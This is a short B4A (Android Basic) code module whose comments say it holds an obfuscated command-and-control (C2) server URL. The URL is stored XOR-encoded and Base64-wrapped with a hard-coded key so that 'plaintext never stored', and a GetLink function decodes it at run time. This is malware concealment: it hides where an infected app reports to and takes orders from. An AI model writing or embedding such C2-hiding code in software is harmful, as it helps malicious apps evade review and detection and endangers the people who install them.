B4A=true
Group=Default Group
ModulesStructureVersion=1
Type=StaticCode
Version=12.8
@EndOfDesignText@
Sub Process_Globals
	' XOR(key) then Base64 — plaintext never stored
	Private Const ENC As String = "JR0XGxZDYkAeGwQvCBFZUVciARkaCyhG"
	Private Const KEY As String = "MickeyMouse"
End Sub

' Returns the C2 base URL (https://...)
Public Sub GetLink As String
	Dim su As StringUtils
	Dim raw() As Byte = su.DecodeBase64(ENC)
	Dim keyb() As Byte = KEY.GetBytes("UTF-8")
	Dim out(raw.Length - 1) As Byte
	Dim i As Int
	For i = 0 To raw.Length - 1
		out(i) = Bit.Xor(raw(i), keyb(i Mod keyb.Length))
	Next
	Return BytesToString(out, 0, out.Length, "UTF-8")
End Sub
